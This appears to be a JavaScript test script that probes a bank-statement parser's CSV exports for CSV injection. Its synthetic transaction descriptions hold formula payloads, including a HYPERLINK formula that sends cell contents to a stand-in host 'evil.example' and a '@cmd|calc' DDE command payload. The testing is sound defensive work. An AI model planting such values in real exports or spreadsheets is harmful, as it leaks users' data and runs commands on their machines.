// cert14 hand-placed probes: export formats, CSV injection, card choices.
import { parseStatement, toCSV } from '../../src/parse.js';
import { verdict, chargesArePositive } from '../../src/verdict.js';
const W = (s, h) => s.length * h * 0.5;
const line = (y, cells, h = 9) => cells.map(([s, x, right]) => ({ str: s, x: right ? x - W(s, h) : x, y, w: W(s, h), h }));
function stmt(header, rows, top = []) {
  let y = 760; const items = [];
  for (const t of top) { items.push(...line(y, t)); y -= 14; }
  items.push(...line(y, header)); y -= 14;
  for (const r of rows) { items.push(...line(y, r)); y -= 13; }
  return [{ items }];
}
// H1: CSV injection through descriptions on a balance-checked bank statement
{
  const rows = [['11/02/2026', '=HYPERLINK("http://evil.example/?x="&A1,"Click")', '', '25.00', '975.00'], ['11/03/2026', '+SUM(1,2)', '', '10.00', '965.00'], ['11/04/2026', '@cmd|calc', '5.00', '', '970.00'], ['11/05/2026', '-2+3 REFUND, "quoted"', '1.00', '', '971.00']];
  const pages = stmt([['Date', 40], ['Description', 110], ['Credits', 420, 1], ['Debits', 490, 1], ['Balance', 560, 1]], rows.map(r => [[r[0], 40], [r[1], 110], ...(r[2] ? [[r[2], 420, 1]] : []), ...(r[3] ? [[r[3], 490, 1]] : []), [r[4], 560, 1]]), [[['Checking account statement', 40]], [['Statement period 11/01/2026 to 11/30/2026', 40]], [['Beginning balance $1,000.00', 40]], [['Ending balance $971.00', 40]]]);
  const res = parseStatement(pages);
  console.log('H1 kind', res.kind, 'rows', res.txns.length, 'check', JSON.stringify({ mm: res.check.mismatches, tc: res.check.totalCheck }));
  for (const f of ['standard', 'split', 'quickbooks', 'xero']) console.log('---', f + '\n' + toCSV(res.txns, f, f === 'quickbooks' ? 'MDY' : f === 'xero' ? 'DMY' : 'ISO'));
}
